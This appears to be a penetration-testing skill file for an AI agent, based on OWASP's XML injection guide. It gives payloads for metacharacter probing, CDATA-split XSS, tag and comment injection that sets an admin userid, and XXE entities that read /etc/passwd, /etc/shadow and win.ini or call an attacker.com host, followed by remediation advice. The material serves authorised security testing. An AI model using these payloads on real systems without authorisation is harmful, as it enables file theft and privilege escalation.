---
name: xml-injection
description: "Test XML processing: tag injection into documents, XML External Entity (XXE) file read, blind XXE, out-of-band detection and exfiltration via parameter entities and a malicious external DTD, and error-based extraction. Use when the application parses XML, SOAP, SVG or Office formats."
---

# XML Injection

> **[11 Injection](../SKILL.md)** · [Methodology](../../../references/methodology.md) · [Rules of engagement](../../../CLAUDE.md)

## Objective

- Identify XML injection points.
- Assess the types of exploits that can be attained and their severities.

## References

- **WSTG (latest):** WSTG-INJT-10 — https://wstg.owasp.org/latest/11-Injection/10-XML_Injection/
- **WSTG 4.2:** WSTG-INPV-07 — Testing for XML Injection

## Technical Background

XML Injection testing is when a tester tries to inject or manipulate an XML document within an application. If the XML parser fails to contextually validate data or is insecurely configured, the test will yield a positive result.

This section describes practical examples of XML Injection. First, an XML-based communication API will be defined and its working principles explained. Then, the discovery method is demonstrated, which inserts XML metacharacters. Once the first step is accomplished, the tester will have information about the XML structure, making it possible to inject XML data and tags (Tag Injection), or exploit the parser's configuration to access local and remote resources (XML External Entity / XXE Injection).

## Manual Testing

Suppose there is a modern web application or web service (such as a SOAP or RESTful API) that accepts XML formatting for user registration.

When a user registers by filling out an HTML form or interacting with a client application, the application sends the user's data in a `POST` request containing an XML payload:

```http
POST /api/addUser HTTP/1.1
Host: www.example.com
Content-Type: application/xml

<?xml version="1.0" encoding="ISO-8859-1"?>
<user>
    <username>tony</username>
    <password>Un6R34kb!e</password>
    <email>s4tan@hell.com</email>
</user>
```

The back-end application parses this XML payload and inserts the parsed values into the database or internal state (often augmenting it with server-generated fields such as `userid`). If the application dynamically constructs XML responses or forwards this XML data to another back-end system by concatenating strings without proper sanitization, it becomes vulnerable to XML structural injection. Alternatively, if the XML parser itself is insecurely configured, it becomes vulnerable to entity-based attacks (XXE).

### Discovery

The first step in order to test an application for the presence of a XML Injection vulnerability consists of trying to insert XML metacharacters.

XML metacharacters are:

- Single and Double Quotes (`'` and `"`): When not sanitized, these characters can throw an exception during XML parsing or allow an attacker to prematurely close an attribute. This occurs when the injected quote matches the character used to enclose the attribute value.

For example, suppose an application uses single quotes for attributes:

`<node attrib='$inputValue'/>`

If the payload `$inputValue = foo'` is provided, the resulting XML becomes:

`<node attrib='foo''/>`

The resulting XML document is malformed and invalid. The exact same logic applies to double quotes (`"`) if the attribute is enclosed in double quotes (e.g., `<node attrib="$inputValue"/>`).

- Angular parentheses: `>` and `<` - By adding an open or closed angular parenthesis in a user input like the following:

`Username = foo<`

the application will build a new node:

```xml
<user>
    <username>foo<</username>
    <password>Un6R34kb!e</password>
    <userid>500</userid>
    <email>s4tan@hell.com</email>
</user>
```

but, because of the presence of the open '<', the resulting XML document is invalid.

- Comment tag: `<!--` and `-->` - This sequence of characters is interpreted as the beginning or end of a comment. So by injecting one of them in Username parameter:

`Username = foo<!--`

the application will build a node like the following:

```xml
<user>
    <username>foo<!--</username>
    <password>Un6R34kb!e</password>
    <userid>500</userid>
    <email>s4tan@hell.com</email>
</user>
```

which won't be a valid XML sequence.

- Ampersand: `&`- The ampersand is used in the XML syntax to represent entities. The format of an entity is `&symbol;`. An entity is mapped to a character in the Unicode character set.

For example:

`<tagnode>&lt;</tagnode>`

is well formed and valid, and represents the `<` ASCII character.

If `&` is not encoded itself with `&amp;`, it could be used to test XML injection.

In fact, if an input like the following is provided:

`Username = &foo`

a new node will be created:

```xml
<user>
    <username>&foo</username>
    <password>Un6R34kb!e</password>
    <userid>500</userid>
    <email>s4tan@hell.com</email>
</user>
```

but, again, the document is not valid: `&foo` is not terminated with `;` and the `&foo;` entity is undefined.

- CDATA section delimiters: `<![CDATA[` and `]]>` - CDATA sections are used to escape blocks of text containing characters which would otherwise be recognized as markup. In other words, characters enclosed in a CDATA section are not parsed by an XML parser.

For example, if there is the need to represent the string `<foo>` inside a text node, a CDATA section may be used:

```xml
<node>
    <![CDATA[<foo>]]>
</node>
```

so that `<foo>` won't be parsed as markup and will be considered as character data.

If a node is created in the following way:

`<username><![CDATA[<$userName]]></username>`

the tester could try to inject the end CDATA string `]]>` in order to try to invalidate the XML document.

`userName = ]]>`

this will become:

`<username><![CDATA[]]>]]></username>`

which is not a valid XML fragment.

Another test is related to CDATA tag. Suppose that the XML document is processed to generate an HTML page. In this case, the CDATA section delimiters may be simply eliminated, without further inspecting their contents. Then, it is possible to inject HTML tags, which will be included in the generated page, completely bypassing existing sanitization routines.

Consider a concrete example. Suppose there is a node containing some text that will be displayed back to the user.

```xml
<html>
    $HTMLCode
</html>
```

Then, an attacker can provide the following input:

```txt
<![CDATA[<]]>script<![CDATA[>]]>alert('xss')<![CDATA[<]]>/script<![CDATA[>]]>
```

and obtain the following node:

```xml
<html>
    <![CDATA[<]]>script<![CDATA[>]]>alert('xss')<![CDATA[<]]>/script<![CDATA[>]]>
</html>
```

During the processing, the CDATA section delimiters are eliminated, generating the following HTML code:

```html
<script>
    alert('XSS')
</script>
```

The result is that the application is vulnerable to XSS.

### Tag Injection

Once the first step is accomplished and the tester maps the XML structure, it is possible to try to inject complete XML tags. This can lead to logic bypasses or privilege escalation if the application uses the parsed XML to make authorization decisions.

Consider a scenario where the user's input is concatenated directly into a back-end XML request. The application dynamically builds the following XML node to communicate with an internal service:

```xml
<user>
    <username>$username</username>
    <password>$password</password>
    <userid>500</userid>
    <email>$email</email>
</user>
```

By manipulating the $email input field, the tester can inject a closing tag for the current element and start a new one. If the injected input is:

```xml
s4tan@hell.com</email><userid>0</userid><email>s4tan@hell.com
```

The back end will generate the following XML:

```xml
<user>
    <username>tony</username>
    <password>Un6R34kb!e</password>
    <userid>500</userid>
    <email>s4tan@hell.com</email><userid>0</userid><email>s4tan@hell.com</email>
</user>
```

The resulting XML is well-formed. Furthermore, it is likely that the XML parser might process the duplicate `<userid>` tags sequentially and overwrite the initial value (`500`) with the last provided value (`0`, often representing an admin ID). In this case, the tester has successfully injected a user with administrative privileges.

The only problem is that the `userid` and `email` tags appear twice. Often, XML documents are validated against a schema or a Document Type Definition (DTD) and will be rejected if they do not comply with strict cardinality rules.

Suppose the back-end XML document is strictly specified by a DTD that enforces exactly one `userid` and one `email` tag per user:

```xml
<!DOCTYPE user [
    <!ELEMENT user (username,password,userid,email) >
    <!ELEMENT username (#PCDATA) >
    <!ELEMENT password (#PCDATA) >
    <!ELEMENT userid (#PCDATA) >
    <!ELEMENT email (#PCDATA) >
]>
```

In this case, the simple tag injection attack shown above will fail validation before any processing occurs.

However, this defense can be bypassed if the tester controls the values of multiple nodes. By injecting an XML comment start sequence (`<!--`) in one field and an XML comment end sequence (`-->`) in another, the tester can hide the original, server-generated nodes.

For example, the tester provides the following payloads for the inputs:

- Username: tony
- Password: `Un6R34kb!e</password><!--`
- Email: `--><userid>0</userid><email>s4tan@hell.com`

The back-end application concatenates these into the XML structure:

```xml
<user>
    <username>tony</username>
    <password>Un6R34kb!e</password><!--</password>
    <userid>500</userid>
    <email>--><userid>0</userid><email>s4tan@hell.com</email>
</user>
```

The original `<userid>500</userid>` node and the duplicate tags have been successfully commented out, leaving only the injected `<userid>0</userid>`. The document now complies with its strict DTD rules, and the privilege escalation is successful.

### XML External Entity (XXE) Injection

The set of valid XML entities can be extended by defining new entities. If the definition of an entity is a URI, the entity is called an external entity. Unless configured to do otherwise, external entities force the XML parser to access the resource specified by the URI, e.g., a file on the local machine or on a remote system. This behavior exposes the application to XML External Entity (XXE) attacks, which can be used to perform denial of service, gain unauthorized access to files, scan internal networks, and perform Server-Side Request Forgery (SSRF).

To test for basic XXE vulnerabilities, one can inject a `DOCTYPE` declaration with an external entity into the XML payload:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE user [ 
    <!ELEMENT user ANY >
    <!ENTITY xxe SYSTEM "file:///dev/random" >
]>
<user>
    <username>&xxe;</username>
    <password>Un6R34kb!e</password>
    <email>s4tan@hell.com</email>
</user>
```

> Note: The `DOCTYPE` name (`user`) matches the document's actual root element, and the `ELEMENT` declaration refers to that same root element - a mismatched or leftover `DOCTYPE`/`ELEMENT` name from a different example (a common copy-paste mistake when adapting XXE payloads to a new endpoint) will still be tolerated by most non-validating parsers, but keeping them consistent avoids failures against any parser that does perform DTD validation.

This test can trigger a Denial of Service on Unix systems if the XML parser attempts to resolve the entity by reading from `/dev/random`, potentially blocking indefinitely (or consuming significant resources) while trying to substitute the entity value.

Other useful payloads to test for local file disclosure include:

```xml
<!ENTITY xxe SYSTEM "file:///etc/passwd" >
<!ENTITY xxe SYSTEM "file:///etc/shadow" >
<!ENTITY xxe SYSTEM "file:///c:/Windows/win.ini" >
<!ENTITY xxe SYSTEM "https://www.attacker.com/text.txt" >
```

The following techniques are covered in detail in [XML Injection — XXE and Advanced Techniques](references/xxe-techniques.md):

- Blind XXE
- XInclude Attacks
- XXE via File Upload
- Escalating Impact: SSRF and Credential Capture
- Filter and WAF Bypass Techniques
- A Note on Modern Parser Defaults

## Automated Testing

- [XML Injection Fuzz Strings (from wfuzz tool)](https://github.com/xmendez/wfuzz/blob/master/wordlist/Injections/XML.txt)
- [XXEinjector](https://github.com/enjoiz/XXEinjector), to automate out-of-band XXE file retrieval
- [oxml_xxe](https://github.com/BuffaloWill/oxml_xxe) and [docem](https://github.com/whitel1st/docem), to embed XXE payloads in Office documents and other XML-based file formats for upload testing
- [interactsh](https://github.com/projectdiscovery/interactsh) or Burp Collaborator, to receive out-of-band callbacks from blind XXE
- [dtd-finder](https://github.com/GoSecure/dtd-finder) - a list of known local DTD file paths, plus a scanner that can enumerate DTDs present on a filesystem or inside a container/Docker image, useful for the local-DTD-repurposing technique above.

## Remediation

The most reliable fix for XXE-class issues is to remove the parser's ability to resolve external resources at all, rather than trying to filter or sanitize XML input. General principles, in order of priority:

- Disable DTD processing entirely wherever the application does not have a genuine business need for it. Most application XML (API payloads, config uploads, form submissions converted to XML) never legitimately needs a DOCTYPE.
- If DTDs cannot be disabled outright, disable resolution of external general and parameter entities, and disable XInclude processing - these are usually separate flags from the DTD toggle, so turning one off does not guarantee the other is off.
- Prefer parser APIs/configuration flags described as "secure processing" where available, but verify what that flag actually covers for the specific parser/version in use rather than assuming it disables everything above.
- Apply this configuration to every parser instantiation in the codebase and its dependencies, not just the main API layer - file upload handling, document conversion/preview generation, import/export jobs, SOAP clients, and third-party libraries each create their own parser instances and must be checked independently.
- Where external entities are a genuine requirement, implement a strict allow-list of permitted URIs/schemes rather than relying on a block-list (deny-list) for dangerous protocols such as `file://` and `ftp://`.
- Apply defense in depth: run XML-parsing processes with least privilege (no access to sensitive files, no outbound network access where not required), and keep XML libraries patched, since parser-level defaults and known bypasses change between versions.

Quick reference by ecosystem (verify against current documentation for the exact library/version in use, since defaults have changed over time and vary by library):

- Java: set `DocumentBuilderFactory`/`SAXParserFactory`/`XMLInputFactory`/`TransformerFactory` (and `Xerces`-based parsers) to disable DOCTYPE declarations, external general/parameter entities, and XInclude.
- .NET: use `XmlReaderSettings` with `DtdProcessing` set to `Prohibit` and `XmlResolver` set to `null` (or a restrictive custom resolver).
- Python: prefer a hardened parsing library (e.g. `defusedxml`) instead of the standard library's XML modules directly; for `lxml`, explicitly leave `resolve_entities` at its safe default (or set it to `False`) and avoid enabling network access on the parser.
- PHP: on PHP 8.0+, `libxml_disable_entity_loader()` is deprecated and largely unnecessary - PHP now requires libxml >= 2.9.0, which disables external entity substitution by default, so a stock `DOMDocument`/`SimpleXML`/`libxml`-based parse on a current PHP version is not exploitable via the classic entity route unless the code explicitly re-enables it (e.g. via `LIBXML_NOENT` combined with `LIBXML_DTDLOAD`). Testers should therefore check for explicit opt-back-in flags on modern PHP rather than assuming the framework needs a disable call; on PHP < 8.0 with older libxml, the disable call is still required. Either way, treat file-upload/document-conversion features that call third-party libraries separately, since those may bundle their own, differently-configured parser.
- Node.js: for `libxmljs`-based parsing, never set `noent: true` on untrusted input; prefer omitting the option (or setting it `false`) and pair with `nonet: true` to also block network-based entity resolution.
- C/C++ (libxml2): avoid the options that enable network/entity loading (e.g. `XML_PARSE_NOENT`, `XML_PARSE_DTDLOAD`) unless explicitly required.

For authoritative, parser-specific configuration snippets, defer to the [XML External Entity (XXE) Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html), which is maintained separately and updated as parser behavior changes.

## Reporting

- **Suggested title:** XML Injection in `<endpoint / parameter>`
- **Severity:** Injection is typically High-Critical (OWASP Top 10 A03); scope by data and command reach.
- **Mappings:** WSTG-INJT-10 / WSTG 4.2 WSTG-INPV-07; add CWE and OWASP Top 10 where applicable.

## Further Reading

- WSTG page: https://wstg.owasp.org/latest/11-Injection/10-XML_Injection/
- [PortSwigger: XML injection](https://portswigger.net/kb/issues/00100700_xml-injection)
- [Gregory Steuck, "XXE (XML eXternal Entity) attack"](https://seclists.org/bugtraq/2002/Oct/420)
- [OWASP XXE Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
- [PortSwigger Web Security Academy - XML External Entity (XXE) Injection](https://portswigger.net/web-security/xxe)
- [PortSwigger Web Security Academy - Blind XXE](https://portswigger.net/web-security/xxe/blind)
- [HackTricks - XXE / XEE](https://book.hacktricks.xyz/pentesting-web/xxe-xee-xml-external-entity)
